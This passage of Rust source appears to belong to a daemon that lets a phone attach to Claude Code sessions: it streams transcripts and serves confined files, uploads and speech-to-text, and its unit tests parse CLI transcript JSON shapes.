        self.cv.subs.lock().retain(|(s, _), _| s != sid);
        self.cv.action_locks.lock().remove(sid);
    }

    /// Attach: the current conversation and a receiver for what follows. With `agent`: that
    /// subagent's transcript (read-only, no prompts or tasks).
    pub fn cv_attach(&self, sid: &Id, agent: Option<&str>) -> Result<(CvAttachResult, broadcast::Receiver<CvEvent>), ApiError> {
        if self.read(|s| !s.sessions.contains_key(sid)) {
            return Err(err(ErrorCode::NotFound, crate::core::NO_SESSION));
        }
        if let Some(a) = agent {
            let path = self.cv_path(sid, Some(a))?;
            let tail = self
                .cv
                .subs
                .lock()
                .entry((sid.clone(), a.to_string()))
                .or_insert_with(|| {
                    let st = TailState { path: Some(path), sidechain: true, ..Default::default() };
                    Arc::new(Tail { tx: broadcast::channel(512).0, st: Mutex::new(st), agents: AtomicU32::new(0) })
                })
                .clone();
            let mut st = tail.st.lock();
            for e in st.poll() {
                let _ = tail.tx.send(e);
            }
            let rx = tail.tx.subscribe();
            let res = CvAttachResult { messages: st.page(), more: st.more_before(), meta: st.meta.clone(), prompt: None, tasks: vec![] };
            return Ok((res, rx));
        }
        let tail = self.cv_tail(sid);
        self.cv_guess_path(sid, &tail);
        let pty = self.pty(sid).ok();
        Ok(self.cv_join(sid, &tail, || pty.as_ref().map(|p| p.screen_text()).unwrap_or_default()))
    }

    /// One more receiver, with everything so far. Whoever is attached already hears first of what is
    /// found here: it is not news again on the next tick. (Kept to itself, a dialog that the second
    /// view came upon was never shown in the first.)
    fn cv_join(&self, sid: &Id, tail: &Tail, read: impl Fn() -> String) -> (CvAttachResult, broadcast::Receiver<CvEvent>) {
        let mut screen = read();
        if cv_ask::dialog(&screen).is_none() && tail.st.lock().prompt.is_some() {
            // In the middle of a redraw? See `cv_tick`.
            std::thread::sleep(Duration::from_millis(40));
            screen = read();
        }
        let mut st = tail.st.lock();
        for e in st.poll() {
            let _ = tail.tx.send(e);
        }
        if let Some(path) = st.path.clone() {
            st.tasks.scan(&path);
        }
        let (prompt_changed, meta_changed) = self.cv_screen_into(sid, &mut st, &screen);
        let running = (!st.tasks.is_empty()).then(|| st.tasks.running());
        let meta_changed = meta_changed || st.meta.tasks_running != running;
        st.meta.tasks_running = running;
        if prompt_changed {
            let _ = tail.tx.send(CvEvent::Prompt { prompt: st.prompt.clone() });
        }
        if meta_changed {
            let _ = tail.tx.send(CvEvent::Meta { meta: st.meta.clone() });
        }
        if let Some(e) = st.tasks_event(true) {
            let _ = tail.tx.send(e);
        }
        // Still under the lock: nothing can slip between the snapshot and the stream.
        let rx = tail.tx.subscribe();
        let res = CvAttachResult {
            messages: st.page(),
            more: st.more_before(),
            meta: st.meta.clone(),
            prompt: st.prompt.clone(),
            tasks: st.tasks.list(),
        };
        (res, rx)
    }

    pub fn cv_history(&self, sid: &Id, before: u64, agent: Option<&str>) -> Result<CvHistoryResult, ApiError> {
        let path = self.cv_path(sid, agent)?;
        let mut f = std::fs::File::open(&path).map_err(|e| err(ErrorCode::NotFound, e.to_string()))?;
        let before = before.min(f.metadata().map(|m| m.len()).unwrap_or(0));
        let mut window = 2u64 << 20;
        loop {
            let start = before.saturating_sub(window);
            let mut buf = vec![0u8; (before - start) as usize];
            f.seek(SeekFrom::Start(start)).and_then(|_| f.read_exact(&mut buf)).map_err(|e| err(ErrorCode::Internal, e.to_string()))?;
            let mut skip = 0usize;
            if start > 0 {
                skip = buf.iter().position(|b| *b == b'\n').map(|i| i + 1).unwrap_or(buf.len());
            }
            let mut st = TailState { sidechain: agent.is_some(), ..Default::default() };
            let _ = st.feed(&buf[skip..], start + skip as u64);
            if st.msgs.len() >= PAGE / 2 || start == 0 || window >= 64 << 20 {
                let n = st.msgs.len();
                let msgs = st.msgs.split_off(n.saturating_sub(PAGE));
                let more = start > 0 || n > PAGE;
                return Ok(CvHistoryResult { messages: msgs, more });
            }
            window *= 4;
        }
    }

    /// The bytes of an image in the session's (or a subagent's) transcript (see `cv_image`).
    pub fn cv_image(&self, sid: &Id, id: &str, max: Option<u32>, agent: Option<&str>) -> Result<CvImageData, ApiError> {
        let path = self.cv_path(sid, agent)?;
        cv_image::serve(&path, id, max)
    }

    /// The prompt the session showed at the last look (`ask_now` looks anew).
    pub(crate) fn cv_current_prompt(&self, sid: &Id) -> Option<CvPrompt> {
        self.cv_known_tail(sid).and_then(|t| t.st.lock().prompt.clone())
    }

    /// Takes a look at the screen now, for a decision that cannot wait for the next tick, and
    /// tells whoever is attached what changed.
    pub(crate) fn cv_look(&self, sid: &Id, screen: &str) -> Option<CvPrompt> {
        let tail = self.cv_tail(sid);
        self.cv_guess_path(sid, &tail);
        let mut st = tail.st.lock();
        for e in st.poll() {
            let _ = tail.tx.send(e);
        }
        let (prompt_changed, meta_changed) = self.cv_screen_into(sid, &mut st, screen);
        if st.news(prompt_changed) {
            let _ = tail.tx.send(CvEvent::Prompt { prompt: st.prompt.clone() });
        }
        if meta_changed {
            let _ = tail.tx.send(CvEvent::Meta { meta: st.meta.clone() });
        }
        st.prompt.clone()
    }

    pub(crate) fn cv_known_tail(&self, sid: &Id) -> Option<Arc<Tail>> {
        self.cv.tails.lock().get(sid).cloned()
    }

    pub(crate) fn cv_asks<R>(&self, tail: &Tail, f: impl FnOnce(&mut Asks) -> R) -> R {
        f(&mut tail.st.lock().asks)
    }

    /// Remembers what a client sent last (see `TailState::mine`).
    pub(crate) fn cv_mine(&self, sid: &Id, text: Option<&str>) {
        self.cv_tail(sid).st.lock().mine = text.map(str::to_string);
    }

    pub(crate) fn cv_mine_now(&self, sid: &Id) -> Option<String> {
        self.cv_known_tail(sid)?.st.lock().mine.clone()
    }

    /// The messages in the CLI's queue.
    pub(crate) fn cv_queued(&self, sid: &Id) -> Vec<String> {
        self.cv_known_tail(sid).map(|t| t.st.lock().meta.queued.iter().map(|q| q.text.clone()).collect()).unwrap_or_default()
    }

    /// A task of the loaded conversation (for actions on it).
    pub(crate) fn cv_task(&self, sid: &Id, id: &str) -> Option<CvTask> {
        let tail = self.cv.tails.lock().get(sid).cloned()?;
        tail.st.lock().tasks.get(id).cloned()
    }

    /// The running tasks of the loaded conversation.
    pub(crate) fn cv_running_tasks(&self, sid: &Id) -> Vec<CvTask> {
        let Some(tail) = self.cv.tails.lock().get(sid).cloned() else { return vec![] };
        tail.st.lock().tasks.list().into_iter().filter(|t| t.status == "running").collect()
    }

    /// The text of a user prompt in the loaded conversation.
    pub(crate) fn cv_user_text(&self, sid: &Id, message_id: &str) -> Option<String> {
        let tail = self.cv.tails.lock().get(sid).cloned()?;
        let st = tail.st.lock();
        let m = st.msgs.iter().find(|m| m.id == message_id && m.role == CvRole::User)?;
        m.blocks.iter().find_map(|b| match b {
            CvBlock::Text { text } => Some(text.clone()),
            _ => None,
        })
    }

    /// The end of a background shell's output file. Agents: their final report (their output
    /// file is their transcript; open it with `cv_attach(sid, agent)`).
    pub fn cv_task_output(&self, sid: &Id, task: &str, max: Option<u32>) -> Result<CvTextResult, ApiError> {
        let t = {
            let tail = self.cv.tails.lock().get(sid).cloned().ok_or_else(|| err(ErrorCode::NotFound, "open the conversation first"))?;
            let st = tail.st.lock();
            st.tasks.get(task).cloned().ok_or_else(|| err(ErrorCode::NotFound, "no such task"))?
        };
        if t.kind == "agent" {
            let text = t.result.or(t.summary).or(t.label).unwrap_or_default();
            return Ok(CvTextResult { size: text.len() as u64, text, truncated: false });
        }
        let path = t.output_file.ok_or_else(|| err(ErrorCode::NotFound, "this task has no output file"))?;
        let real = self.cv_confined(sid, &path)?;
        read_text(&real, max.map(|m| m as u64).unwrap_or(64 << 10).min(MAX_READ), true)
    }

    /// A file the conversation named: the plan file, a saved full tool output, a task's output.
    /// Nothing else can be read this way.
    pub fn cv_file(&self, sid: &Id, path: &str) -> Result<CvTextResult, ApiError> {
        let named = {
            let tail = self.cv.tails.lock().get(sid).cloned().ok_or_else(|| err(ErrorCode::NotFound, "open the conversation first"))?;
            let st = tail.st.lock();
            st.meta.plan_file.as_deref() == Some(path)
                || st.tasks.list().iter().any(|t| t.output_file.as_deref() == Some(path))
                || st.msgs.iter().any(|m| {
                    m.blocks
                        .iter()
                        .any(|b| matches!(b, CvBlock::ToolResult { meta: Some(x), .. } if x.full_output.as_deref() == Some(path)))
                })
        };
        if !named {
            return Err(err(ErrorCode::Forbidden, "this file is not part of the conversation"));
        }
        read_text(&self.cv_confined(sid, path)?, MAX_READ, false)
    }

    /// A file the conversation named, if it is one the phone may read (see `ReadRoots`).
    fn cv_confined(&self, sid: &Id, path: &str) -> Result<PathBuf, ApiError> {
        // A project folder macOS guards stays out until it may be read (permissions::Gate).
        let cwd = self.read(|s| s.sessions.get(sid).map(|x| x.cwd.clone())).filter(|c| self.folder_ok(Path::new(c)));
        confined(Path::new(path), &read_roots(&self.claude_dirs(sid), cwd.as_deref()))
            .ok_or_else(|| err(ErrorCode::Forbidden, "this file is outside the conversation's folders"))
    }

    pub fn cv_commands(&self, sid: &Id) -> Vec<CvCommand> {
        let mut out = cv_commands::builtin();
        let cwd = self.read(|s| s.sessions.get(sid).map(|x| x.cwd.clone())).unwrap_or_default();
        if !cwd.is_empty() && self.folder_ok(Path::new(&cwd)) {
            cv_commands::collect_commands(&Path::new(&cwd).join(".claude/commands"), "", "project", &mut out, 0);
            cv_commands::collect_skills(&Path::new(&cwd).join(".claude/skills"), "", "skill", &mut out);
        }
        if let Some(c) = self.claude_dir_of(sid) {
            cv_commands::collect_commands(&c.join("commands"), "", "user", &mut out, 0);
            cv_commands::collect_skills(&c.join("skills"), "", "skill", &mut out);
            cv_commands::collect_plugins(&c, &mut out);
        }
        // Skills (also from plugins and bundled ones) as the session itself listed them.
        if let Some(t) = self.cv.tails.lock().get(sid) {
            let have: HashSet<String> = out.iter().flat_map(|c| std::iter::once(c.name.clone()).chain(c.aliases.iter().cloned())).collect();
            for (n, d) in t.st.lock().skills.iter() {
                if !have.contains(n) {
                    let plugin = n.contains(':');
                    out.push(CvCommand {
                        name: n.clone(),
                        description: d.chars().take(160).collect(),
                        source: if plugin { "plugin" } else { "skill" }.into(),
                        group: Some(if plugin { "plugins" } else { "skills" }.into()),
                        kind: Some("prompt".into()),
                        ..Default::default()
                    });
                }
            }
        }
        // First one wins: built-in, then project, then user.
        let mut seen = HashSet::new();
        out.retain(|c| seen.insert(c.name.clone()));
        out.sort_by(|a, b| a.name.cmp(&b.name));
        out
    }

    pub fn cv_files(&self, sid: &Id, query: &str) -> Vec<String> {
        let Some(cwd) = self.read(|s| s.sessions.get(sid).map(|x| x.cwd.clone())).filter(|c| self.folder_ok(Path::new(c))) else {
            return vec![];
        };
        let files = list_files(Path::new(&cwd));
        match_files(&files, query, 40)
    }

    pub fn cv_upload(&self, sid: &Id, name: &str, data: &str, piece: Option<UploadPiece>) -> Result<UploadResult, na_protocol::ApiError> {
        if self.read(|s| !s.sessions.contains_key(sid)) {
            return Err(err(ErrorCode::NotFound, crate::core::NO_SESSION));
        }
        match piece {
            Some(p) => store_piece(&self.paths.root, sid, name, data, &p),
            None => store_upload(&self.paths.root, sid, name, data),
        }
    }

    /// A chat's upload in pieces was stopped or failed: its part goes.
    pub fn cv_upload_cancel(&self, sid: &Id, id: &str) -> Result<(), na_protocol::ApiError> {
        if self.read(|s| !s.sessions.contains_key(sid)) {
            return Err(err(ErrorCode::NotFound, crate::core::NO_SESSION));
        }
        crate::files::drop_part(&self.paths.root.join("uploads").join(safe_name(sid)), id)
    }

    /// Speech to text with the local Parakeet model; blocks (run it on a blocking thread).
    pub fn cv_transcribe(&self, audio: &str) -> Result<TranscribeResult, na_protocol::ApiError> {
        if audio.len() > 16_000 * 2 * 120 * 4 / 3 + 16 {
            return Err(err(ErrorCode::BadRequest, "recording is longer than two minutes"));
        }
        let bytes =
            base64::engine::general_purpose::STANDARD.decode(audio.trim()).map_err(|_| err(ErrorCode::BadRequest, "not valid base64"))?;
        if bytes.len() > 16_000 * 2 * 120 {
            return Err(err(ErrorCode::BadRequest, "recording is longer than two minutes"));
        }
        let samples: Vec<f32> = bytes.as_chunks::<2>().0.iter().map(|b| i16::from_le_bytes(*b) as f32 / 32768.0).collect();
        if samples.len() < 1600 {
            return Ok(TranscribeResult { text: String::new() });
        }
        let stt = {
            let mut g = self.cv.stt.lock();
            match g.as_mut() {
                Some((s, used)) => {
                    *used = Instant::now();
                    s.clone()
                }
                None => {
                    let dir = self.paths.root.join("models").join(na_voice::models::PARAKEET);
                    if !dir.exists() {
                        return Err(err(
                            ErrorCode::NotFound,
                            "Speech to text needs the voice models: download them in Settings → Voice on the computer.",
                        ));
                    }
                    let threads = std::thread::available_parallelism().map(|n| n.get().clamp(2, 4) as i32).unwrap_or(2);
                    // The call's instance when one is loaded (one Parakeet per daemon, D74).
                    let s = crate::speech::parakeet(dir, threads).map_err(|e| err(ErrorCode::Internal, format!("{e:#}")))?;
                    *g = Some((s.clone(), Instant::now()));
                    s
                }
            }
        };
        let text = stt.transcribe(&samples).map_err(|e| err(ErrorCode::Internal, format!("{e:#}")))?;
        Ok(TranscribeResult { text })
    }

    pub async fn cv_handle(self: &Arc<Self>, req: Request) -> Option<Result<Value, na_protocol::ApiError>> {
        Some(match req {
            Request::CvHistory { sid, before, agent } => {
                let core = self.clone();
                match tokio::task::spawn_blocking(move || core.cv_history(&sid, before, agent.as_deref())).await {
                    Ok(r) => r.map(|r| json!(r)),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            Request::CvImage { sid, id, max, agent } => {
                let core = self.clone();
                match tokio::task::spawn_blocking(move || core.cv_image(&sid, &id, max, agent.as_deref())).await {
                    Ok(r) => r.map(|r| json!(r)),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            Request::CvCommands { sid } => {
                let core = self.clone();
                tokio::task::spawn_blocking(move || json!(core.cv_commands(&sid)))
                    .await
                    .map_err(|e| err(ErrorCode::Internal, e.to_string()))
            }
            Request::CvFiles { sid, query } => {
                let core = self.clone();
                tokio::task::spawn_blocking(move || json!(core.cv_files(&sid, &query)))
                    .await
                    .map_err(|e| err(ErrorCode::Internal, e.to_string()))
            }
            Request::Upload { sid, name, data, id, offset, last, size } => {
                let core = self.clone();
                let piece = id.map(|id| UploadPiece { id, offset: offset.unwrap_or(0), last: last.unwrap_or(false), size });
                match tokio::task::spawn_blocking(move || core.cv_upload(&sid, &name, &data, piece)).await {
                    Ok(r) => r.map(|r| json!(r)),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            Request::UploadCancel { sid, id } => {
                let core = self.clone();
                match tokio::task::spawn_blocking(move || core.cv_upload_cancel(&sid, &id)).await {
                    Ok(r) => r.map(|_| Value::Null),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            Request::CvAction { sid, action } => self.cv_action(&sid, action).await.map(|_| Value::Null),
            Request::CvTaskOutput { sid, task, max } => {
                let core = self.clone();
                match tokio::task::spawn_blocking(move || core.cv_task_output(&sid, &task, max)).await {
                    Ok(r) => r.map(|r| json!(r)),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            Request::CvFile { sid, path } => {
                let core = self.clone();
                match tokio::task::spawn_blocking(move || core.cv_file(&sid, &path)).await {
                    Ok(r) => r.map(|r| json!(r)),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            Request::Transcribe { audio, .. } => {
                let core = self.clone();
                match tokio::task::spawn_blocking(move || core.cv_transcribe(&audio)).await {
                    Ok(r) => r.map(|r| json!(r)),
                    Err(e) => Err(err(ErrorCode::Internal, e.to_string())),
                }
            }
            _ => return None,
        })
    }
}

/// Removes uploads older than the retention time.
fn prune_uploads(root: &Path) {
    let Ok(rd) = std::fs::read_dir(root) else { return };
    for d in rd.flatten() {
        let Ok(files) = std::fs::read_dir(d.path()) else { continue };
        let mut empty = true;
        for f in files.flatten() {
            let old = f
                .metadata()
                .and_then(|m| m.modified())
                .ok()
                .and_then(|t| SystemTime::now().duration_since(t).ok())
                .is_some_and(|age| age > UPLOAD_TTL);
            if old {
                let _ = std::fs::remove_file(f.path());
            } else {
                empty = false;
            }
        }
        if empty {
            let _ = std::fs::remove_dir(d.path());
        }
    }
}

/// One piece of a chat's upload (`Upload` with `id`).
pub struct UploadPiece {
    pub id: String,
    pub offset: u64,
    pub last: bool,
    pub size: Option<u64>,
}

/// Chat uploads in pieces finished lately (`<session>/<id>` → path): the last piece sent again
/// (its answer was lost with the connection) gets the same path instead of "lost a piece".
static PIECES_DONE: std::sync::Mutex<Vec<(String, String)>> = std::sync::Mutex::new(Vec::new());

/// One piece of a file for a chat, up to 1 GiB in all, any kind of file (Claude reads it by its
/// path): into `<root>/uploads/<session>/.na-upload-<id>.part`, which the last piece makes
/// `<stamp>-<name>` there (private). Until then the answer's path is empty.
fn store_piece(root_dir: &Path, sid: &str, name: &str, data: &str, p: &UploadPiece) -> Result<UploadResult, na_protocol::ApiError> {
    let name = safe_name(name);
    let root = root_dir.join("uploads");
    let dir = root.join(safe_name(sid));
    let key = format!("{}/{}", safe_name(sid), p.id);
    if p.last && !dir.join(format!(".na-upload-{}.part", p.id)).exists() {
        let done = PIECES_DONE.lock().unwrap_or_else(|e| e.into_inner()).iter().find(|(k, _)| *k == key).map(|(_, v)| v.clone());
        if let Some(path) = done {
            return Ok(UploadResult { path });
        }
    }
    if p.offset == 0 {
        prune_uploads(&root);
    }
    std::fs::create_dir_all(&dir).map_err(|e| err(ErrorCode::Internal, e.to_string()))?;
    let piece = crate::files::put_piece(&dir, &p.id, p.offset, data, p.last, p.size, crate::files::MAX_UPLOAD)?;
    #[cfg(unix)]
    if p.offset == 0 {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(&piece.part, std::fs::Permissions::from_mode(0o600));
    }
    if !piece.done {
        return Ok(UploadResult { path: String::new() });
    }
    let path = dir.join(format!("{}-{name}", crate::core::now_ms()));
    std::fs::rename(&piece.part, &path).map_err(|e| err(ErrorCode::Internal, format!("Could not finish the upload: {e}")))?;
    let path = path.to_string_lossy().into_owned();
    let mut done = PIECES_DONE.lock().unwrap_or_else(|e| e.into_inner());
    if done.len() >= 16 {
        done.remove(0);
    }
    done.push((key, path.clone()));
    Ok(UploadResult { path })
}

/// Validates and writes one uploaded file under `<root>/uploads/<session>/`.
fn store_upload(root_dir: &std::path::Path, sid: &str, name: &str, data: &str) -> Result<UploadResult, na_protocol::ApiError> {
    let name = safe_name(name);
    let ext = name.rsplit('.').next().unwrap_or("").to_lowercase();
    if !UPLOAD_EXT.contains(&ext.as_str()) {
        return Err(err(ErrorCode::BadRequest, "only images (and PDF or text files) can be added"));
    }
    if data.len() > MAX_UPLOAD * 4 / 3 + 16 {
        return Err(err(ErrorCode::BadRequest, "file is larger than 12 MB"));
    }
    let bytes =
        base64::engine::general_purpose::STANDARD.decode(data.trim()).map_err(|_| err(ErrorCode::BadRequest, "not valid base64"))?;
    if bytes.is_empty() || bytes.len() > MAX_UPLOAD {
        return Err(err(ErrorCode::BadRequest, "file is empty or larger than 12 MB"));
    }
    let root = root_dir.join("uploads");
    let dir = root.join(safe_name(sid));
    std::fs::create_dir_all(&dir).map_err(|e| err(ErrorCode::Internal, e.to_string()))?;
    prune_uploads(&root);
    let stamp = crate::core::now_ms();
    let path = dir.join(format!("{stamp}-{name}"));
    crate::paths::write_private(&path, &bytes).map_err(|e| err(ErrorCode::Internal, e.to_string()))?;
    Ok(UploadResult { path: path.to_string_lossy().into_owned() })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_a_new_activity_word_is_news() {
        let k = |s: &str| activity_key(Some(s));
        assert_eq!(k("✻ Pondering… (12s · ↓ 1.2k tokens · esc to interrupt)"), Some("Pondering".into()));
        assert_eq!(k("✶ Pondering… (13s · ↓ 1.3k tokens · esc to interrupt)"), k("✻ Pondering… (12s · ↓ 1.2k tokens)"));
        assert_ne!(k("✻ Pondering… (12s)"), k("✻ Reading files… (12s)"));
        assert_eq!(k("auto mode on (shift+tab to cycle) · esc to interrupt"), Some(String::new()));
        assert_eq!(activity_key(None), None);
    }

    fn feed(lines: &[Value]) -> (TailState, Vec<CvEvent>) {
        let mut data = String::new();
        for l in lines {
            data.push_str(&l.to_string());
            data.push('\n');
        }
        let mut st = TailState::default();
        let (evs, _) = st.feed(data.as_bytes(), 0);
        (st, evs)
    }

    /// Shapes as Claude Code 2.1.341 writes them (keys and order from real sessions, values made up;
    /// the advice itself is an encrypted blob there).
    #[test]
    fn advisor_and_ultracode_from_the_transcript() {
        let usage = json!({"input_tokens": 3, "iterations": [
            {"type": "message", "input_tokens": 3},
            {"type": "advisor_message", "model": "claude-fable-5-2", "input_tokens": 900, "output_tokens": 40},
            {"type": "message", "input_tokens": 3}
        ]});
        let (st, evs) = feed(&[
            json!({"type":"attachment","uuid":"a0","attachment":{"type":"advisor_tool","available":true,"model":"cc/claude-fable-5-2","toolChange":"add"}}),
            json!({"type":"assistant","uuid":"x1","message":{"id":"msg_a","role":"assistant","model":"claude-opus-5-5","content":[{"type":"server_tool_use","id":"srvtoolu_1","name":"advisor","input":{}}],"usage":usage}}),
            json!({"type":"assistant","uuid":"x2","message":{"id":"msg_a","role":"assistant","model":"claude-opus-5-5","content":[{"type":"advisor_tool_result","tool_use_id":"srvtoolu_1","content":{"type":"advisor_redacted_result","encrypted_content":"AAAA"}}],"usage":usage}}),
            json!({"type":"assistant","uuid":"x3","message":{"id":"msg_b","role":"assistant","content":[{"type":"advisor_tool_result_error","tool_use_id":"srvtoolu_2","content":{"type":"advisor_tool_result_error","error_code":"unavailable"}}]}}),
        ]);
        assert_eq!(st.meta.advisor.as_deref(), Some("cc/claude-fable-5-2"));
        let blocks: Vec<&CvBlock> = st.msgs.iter().flat_map(|m| &m.blocks).collect();
        let fable = Some("claude-fable-5-2".to_string());
        assert_eq!(blocks[0], &CvBlock::Advisor { id: "srvtoolu_1".into(), status: "advising".into(), model: fable.clone() });
        assert_eq!(blocks[1], &CvBlock::Advisor { id: "srvtoolu_1".into(), status: "reviewed".into(), model: fable });
        assert!(matches!(blocks[2], CvBlock::Advisor { status, .. } if status == "unavailable"));
        assert!(evs.iter().any(|e| matches!(e, CvEvent::Upsert { .. })));

        // `/advisor` (the menu): the command line, then its output.
        let cmd = |args: &str| json!({"type":"user","uuid":"c","message":{"role":"user","content":format!("<command-name>/effort</command-name>\n            <command-message>effort</command-message>\n            <command-args>{args}</command-args>")}});
        let out = |text: &str, u: &str| json!({"type":"user","uuid":u,"message":{"role":"user","content":format!("<local-command-stdout>{text}</local-command-stdout>")}});
        let (st, _) = feed(&[out("Advisor set to Fable 5.2", "o1")]);
        assert_eq!(st.meta.advisor.as_deref(), Some("Fable 5.2"));
        let (st, _) = feed(&[out("Advisor set to Fable 5.2", "o1"), out("Advisor disabled", "o2")]);
        assert_eq!(st.meta.advisor.as_deref(), Some(""));

        // Ultracode: the CLI entering it, `/effort ultracode on|off`.
        let (st, _) = feed(&[json!({"type":"attachment","uuid":"u0","attachment":{"type":"ultra_effort_enter","reminderType":"full"}})]);
        assert_eq!(st.meta.ultracode, Some(true));
        let (st, _) = feed(&[cmd("ultracode on"), cmd("ultracode off")]);
        assert_eq!(st.meta.ultracode, Some(false));
        let (st, _) = feed(&[cmd("high")]);
        assert_eq!(st.meta.ultracode, None);
    }

    /// Loops and workflows as the CLI writes them (2.1.341 shapes, values made up).
    #[test]
    fn loops_and_workflows_become_tasks() {
        let wake = |id: &str, ts: &str, noop: bool| {
            vec![
                json!({"type":"assistant","uuid":format!("a{id}"),"timestamp":ts,"message":{"id":format!("m{id}"),"role":"assistant","content":[{"type":"tool_use","id":format!("tu{id}"),"name":"ScheduleWakeup","input":{"delaySeconds":1800,"reason":"Check the deploy again","prompt":"Check the deploy and continue.","noop":noop}}]}}),
                json!({"type":"user","uuid":format!("r{id}"),"timestamp":ts,"message":{"role":"user","content":[{"type":"tool_result","tool_use_id":format!("tu{id}"),"content":"Next wakeup scheduled for 09:13:00 (in 1833s)."}]},"toolUseResult":{"scheduledFor":1795767180000i64 + if noop { 60_000 } else { 0 },"clampedDelaySeconds":1800,"wasClamped":false}}),
            ]
        };
        let fire = |id: &str| json!({"type":"system","uuid":format!("f{id}"),"timestamp":"2026-11-27T09:13:00Z","subtype":"scheduled_task_fire","content":"Claude resuming /loop wakeup (Nov 27 9:13am)","isMeta":false,"taskId":id,"cron":"13 9 * * *","prompt":"Check the deploy and continue.","taskKind":"loop","cronKind":"loop"});
        let end = |id: &str| json!({"type":"system","uuid":format!("e{id}"),"subtype":"turn_duration","durationMs":1000,"isMeta":false});
        // Booked (a noop booking books too), fired twice with a new task id each time, booked again.
        let mut lines = wake("1", "2026-11-27T08:42:00Z", false);
        lines.extend(wake("2", "2026-11-27T08:43:00Z", true));
        lines.extend([end("1"), fire("a11f521b")]);
        lines.extend(wake("3", "2026-11-27T09:14:00Z", false));
        lines.extend([end("2"), fire("e8f7da12")]);
        let (st, _) = feed(&lines);
        let t = st.tasks.get(cv_tasks::WAKEUP).expect("self-paced loop");
        assert_eq!((t.kind.as_str(), t.status.as_str(), t.runs, t.next_run), ("loop", "running", Some(2), None));
        assert_eq!((t.schedule.as_deref(), t.description.as_str()), (Some("self-paced"), "Check the deploy and continue."));
        assert!(st.tasks.get("a11f521b").is_none(), "a wakeup is a run of the loop, not a task of its own");
        // A tick that books no next run ends the loop.
        lines.push(end("3"));
        let (st, _) = feed(&lines);
        assert_eq!(st.tasks.get(cv_tasks::WAKEUP).unwrap().status, "completed");
        // Booked, then stopped (`{stop: true}`).
        let mut lines = wake("1", "2026-11-27T08:42:00Z", false);
        assert_eq!(feed(&lines).0.tasks.get(cv_tasks::WAKEUP).unwrap().next_run, Some(1795767180000));
        lines.extend([
            json!({"type":"assistant","uuid":"s1","message":{"id":"ms","role":"assistant","content":[{"type":"tool_use","id":"tus","name":"ScheduleWakeup","input":{"stop":true}}]}}),
            json!({"type":"user","uuid":"s2","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"tus","content":"Loop stopped"}]},"toolUseResult":{"scheduledFor":0,"clampedDelaySeconds":0,"wasClamped":false,"stopped":true,"cancelledWakeups":1}}),
        ]);
        assert_eq!(feed(&lines).0.tasks.get(cv_tasks::WAKEUP).unwrap().status, "stopped");
        // A workflow.
        let (st, _) = feed(&[
            json!({"type":"assistant","uuid":"g1","message":{"id":"m2","role":"assistant","content":[{"type":"tool_use","id":"tu_g","name":"Workflow","input":{"script":"agents.map(...)"}}]}}),
            json!({"type":"user","uuid":"g2","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"tu_g","content":"Workflow started"}]},"toolUseResult":{"status":"async_launched","taskId":"wf_12345","taskType":"local_workflow","workflowName":"review-sweep","runId":"run_1","summary":"Reviews every changed file","transcriptDir":"/t","scriptPath":"/s"}}),
        ]);
        let wf = st.tasks.get("wf_12345").expect("workflow");
        assert_eq!((wf.kind.as_str(), wf.status.as_str(), wf.description.as_str()), ("workflow", "running", "review-sweep"));
    }

    #[test]
    fn effort_comes_from_effort_output_screen_and_settings() {
        // Both shapes the CLI writes: a system `local_command` line and a user stdout line.
        let (st, _) = feed(&[
            json!({"type":"system","subtype":"local_command","uuid":"s1","content":"<local-command-stdout>Set effort level to \u{1b}[1mhigh\u{1b}[22m (saved as your default for new sessions): Deeper reasoning</local-command-stdout>"}),
        ]);
        assert_eq!(st.meta.effort.as_deref(), Some("high"));
        let (mut st, _) = feed(&[
            json!({"type":"user","uuid":"o","message":{"role":"user","content":"<local-command-stdout>Set effort level to low (this session only): Quick answers</local-command-stdout>"}}),
        ]);
        assert_eq!(st.meta.effort.as_deref(), Some("low"));
        assert_eq!(effort_from_output("Ultracode off. Effort stays xhigh."), Some("xhigh".into()));
        assert_eq!(effort_from_output("Effort level set to auto"), Some(String::new()));
        assert_eq!(effort_from_output("Set model to opus"), None);
        // The status line: only a change there counts, so the transcript is not overridden on every tick.
        let screen = "  ⏵⏵ accept edits on\n  ◐ medium · /effort\n";
        assert_eq!(detect_effort(screen), Some("medium"));
        assert_eq!(detect_effort("> /effort high\n"), None);
        assert!(st.see_effort(detect_effort(screen)));
        assert_eq!(st.meta.effort.as_deref(), Some("medium"));
        assert!(!st.see_effort(Some("medium")));
        // Settings: per model first, then the global default.
        let dir = std::env::temp_dir().join(format!("na-effort-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("settings.json"), r#"{"effortLevel":"low","modelSettings":{"claude-opus-5-5":{"effortLevel":"max"}}}"#)
            .unwrap();
        assert_eq!(settings_effort(&dir, Some("claude-opus-5-5")).as_deref(), Some("max"));
        assert_eq!(settings_effort(&dir, Some("claude-haiku-5-5")).as_deref(), Some("low"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn assistant_blocks_merge_and_tool_results_pair() {
        let (st, evs) = feed(&[
            json!({"type":"user","uuid":"u1","timestamp":"2026-10-30T10:00:00.000Z","message":{"role":"user","content":"list files"}}),
            json!({"type":"assistant","uuid":"a1","timestamp":"2026-10-30T10:00:01.000Z","message":{"id":"msg_1","model":"claude-haiku-5-5","role":"assistant",
                "content":[{"type":"thinking","thinking":"","signature":"x"}],"usage":{"input_tokens":3,"cache_read_input_tokens":100,"cache_creation_input_tokens":20,"output_tokens":5}}}),
            json!({"type":"assistant","uuid":"a2","message":{"id":"msg_1","model":"claude-haiku-5-5","role":"assistant",
                "content":[{"type":"tool_use","id":"toolu_1","name":"Bash","input":{"command":"ls"}}]}}),
            json!({"type":"user","uuid":"u2","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"toolu_1","content":"a.txt\nb.txt","is_error":false}]},"toolUseResult":{"stdout":"a.txt"}}),
